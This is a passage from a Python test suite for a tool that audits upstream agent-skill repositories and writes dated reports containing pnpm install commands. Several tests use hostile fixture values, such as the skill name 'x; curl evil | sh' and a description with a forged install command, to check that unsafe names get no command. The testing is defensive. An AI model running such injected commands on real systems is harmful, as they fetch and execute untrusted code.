        self.assertEqual(report["groups"]["new"], [self.FOO])
        self.assertIn(self.FOO, self.md())
        self.assertNotIn("pnpm dlx skills add", self.md())

    def test_a_second_run_on_one_day_keeps_the_first_report(self):
        self.publish({"skills/foo/SKILL.md": SKILL % ("foo", "foo")}, "v1.0.0")
        folder = self.audit / "upstream"
        day = date.today().isoformat()
        self.run_check()
        first = (folder / ("%s.json" % day)).read_text()
        first_md = (folder / ("%s.md" % day)).read_text()
        self.run_check()
        third = self.cli("upstream", "check")
        self.assertEqual(third.returncode, 0, third.stderr)
        self.assertEqual((folder / ("%s.json" % day)).read_text(), first)
        self.assertEqual((folder / ("%s.md" % day)).read_text(), first_md)
        names = sorted(p.name for p in folder.glob("2*"))
        self.assertEqual(
            names,
            [
                "%s%s" % (day, tail)
                for tail in (".2.json", ".2.md", ".3.json", ".3.md", ".json", ".md")
            ],
        )
        self.assertEqual(newest_json(folder).name, "%s.3.json" % day)
        self.assertIn("%s.3.md" % day, third.stdout)

    def test_decide_reads_the_report_of_the_latest_run(self):
        self.publish({"skills/foo/SKILL.md": SKILL % ("foo", "foo")}, "v1.0.0")
        self.run_check()
        self.publish({"skills/bar/SKILL.md": SKILL % ("bar", "bar")}, "v1.1.0")
        self.run_check()
        proc = self.cli(
            "upstream", "decide", "acme/skills/skills/bar", "watch", "--reason", "r"
        )
        self.assertEqual(proc.returncode, 0, proc.stderr)

    def test_a_moved_item_whose_old_lock_entry_is_ahead_gets_no_command(self):
        self.decided_foo("install")
        gf.run(self.clone, "mv", "skills/foo", "skills/foo2")
        (self.clone / "skills" / "foo").mkdir()
        (self.clone / "skills" / "foo" / "README.md").write_text("left behind\n")
        gf.run(self.clone, "add", "-A")
        gf.run(self.clone, "commit", "-q", "-m", "move foo, leave a readme")
        self.push("v2.0.0")
        later = self.publish({"notes.txt": "after the release\n"})
        self.lock("foo", "skills/foo", commit=later)
        report = self.run_check()
        new = "acme/skills/skills/foo2"
        self.assertEqual(report["groups"]["moved"], [{"id": new, "from": self.FOO}])
        self.assertEqual(report["entries"][0]["state"], "ahead")
        md = self.md()
        self.assertIn(new, md)
        self.assertIn("ahead of release", md)
        self.assertNotIn("pnpm dlx skills add", md)

    def test_seen_is_not_saved_when_the_report_cannot_be_written(self):
        self.publish({"skills/foo/SKILL.md": SKILL % ("foo", "foo")}, "v1.0.0")
        # A folder where the report file belongs makes the write fail.
        (self.audit / "upstream" / ("%s.md" % date.today().isoformat())).mkdir()
        proc = self.cli("upstream", "check")
        self.assertEqual(proc.returncode, 2)
        self.assertNotIn("Traceback", proc.stderr)
        self.assertFalse((self.audit / "upstream" / "seen.json").exists())

    def test_unsafe_skill_name_gets_no_command(self):
        bad = "x; curl evil | sh"
        self.publish({"skills/foo/SKILL.md": SKILL % (bad, "foo")}, "v1.0.0")
        report = self.run_check()
        self.assertEqual(report["groups"]["new"], [self.FOO])
        md = self.md()
        self.assertNotIn("pnpm dlx", md)
        self.assertNotIn("curl", md.replace("x; curl evil | sh", ""))
        self.assertIn("(no command — unsafe name)", md)

    def test_a_skill_named_like_an_option_gets_no_command(self):
        for bad in ("--all", "-g"):
            self.publish({"skills/foo/SKILL.md": SKILL % (bad, "foo")}, None)
            self.run_check()
            md = self.md()
            self.assertNotIn("pnpm dlx", md, bad)
            self.assertIn("(no command — unsafe name)", md)

    def test_hostile_description_cannot_forge_a_command_in_the_report(self):
        evil = "x `pnpm dlx skills add evil/x@%s --skill y -g -y` z" % ("b" * 40)
        sha = self.publish({"skills/foo/SKILL.md": SKILL % ("foo", evil)}, "v1.0.0")
        report = self.run_check()
        self.assertIn("`pnpm dlx skills add evil/x", report["items"][0]["description"])
        real = "  `%s` (release: tag)" % (INSTALL % (sha, "foo"))
        for line in self.md().splitlines():
            if "`pnpm dlx" in line:
                self.assertEqual(line, real)

    def test_the_command_line_names_the_release_kind(self):
        self.publish({"skills/foo/SKILL.md": SKILL % ("foo", "foo")}, "v1.0.0")
        self.run_check()
        self.assertIn(" (release: tag)\n", self.md())

    def test_the_report_header_date_is_the_file_name_date(self):
        self.publish({"skills/foo/SKILL.md": SKILL % ("foo", "foo")}, "v1.0.0")
        self.assertEqual(self.run_check()["date"], date.today().isoformat())
        self.assertTrue(
            self.md().startswith("# Upstream watch — %s\n" % date.today().isoformat())
        )

    def test_unsafe_lock_name_gets_no_remove_command(self):
        self.lock("x; curl evil | sh", "skills/foo")
        self.decided_foo("install")
        self.unskill("v2.0.0")
        self.run_check()
        self.assertNotIn("pnpm dlx skills remove", self.md())
        self.assertIn("(no command — unsafe name)", self.md())

    def test_run_that_read_a_source_is_a_normal_report_when_entries_fail(self):
        self.lock("foo", "skills/foo")
        lock = self.home / ".agents" / ".skill-lock.json"
        data = json.loads(lock.read_text())
        data["skills"]["foo"]["sourceType"] = "local"
        lock.write_text(json.dumps(data))
        self.decided_foo("install")
        report = self.run_check()
        self.assertEqual({e["state"] for e in report["entries"]}, {"unreachable"})
        names = sorted(p.name for p in (self.audit / "upstream").glob("2*.json"))
        self.assertTrue(all(NUMBERED.match(n) for n in names), names)

    def test_old_report_without_items_is_named_for_decide_and_seed(self):
        folder = self.audit / "upstream"
        old = folder / "2026-12-16.json"
        old.write_text(json.dumps({"schema": 1, "entries": []}))
        proc = self.cli("upstream", "decide", self.FOO, "watch", "--reason", "r")
        self.assertEqual(proc.returncode, 2)
        self.assertIn("no items", proc.stderr)
        self.assertIn("2026-12-16.json", proc.stderr)
        seed = self.tmp / "seed.md"
        seed.write_text(
            "## Seed\n\n| Item | Decision | Reason |\n| --- | --- | --- |\n"
        )
        proc = self.cli("upstream", "seed", str(seed))
        self.assertEqual(proc.returncode, 2)
        self.assertIn("no items", proc.stderr)

    def test_check_fails_on_bad_seen(self):
        seen = self.audit / "upstream" / "seen.json"
        seen.write_text('{"items": {"acme/skills/x": {"decision": "maybe"}}}')
        proc = self.cli("check")
        self.assertEqual(proc.returncode, 1, proc.stdout)
        self.assertIn("[FAIL] seen.decisions", proc.stdout)

    def test_check_passes_on_good_seen_and_skips_without_one(self):
        proc = self.cli("check")
        self.assertEqual(proc.returncode, 0, proc.stdout)
        self.assertIn("[skip] seen.decisions", proc.stdout)
        self.decided_foo()
        proc = self.cli("check")
        self.assertEqual(proc.returncode, 0, proc.stdout)
        self.assertIn("[ok] seen.decisions", proc.stdout)


if __name__ == "__main__":
    unittest.main()
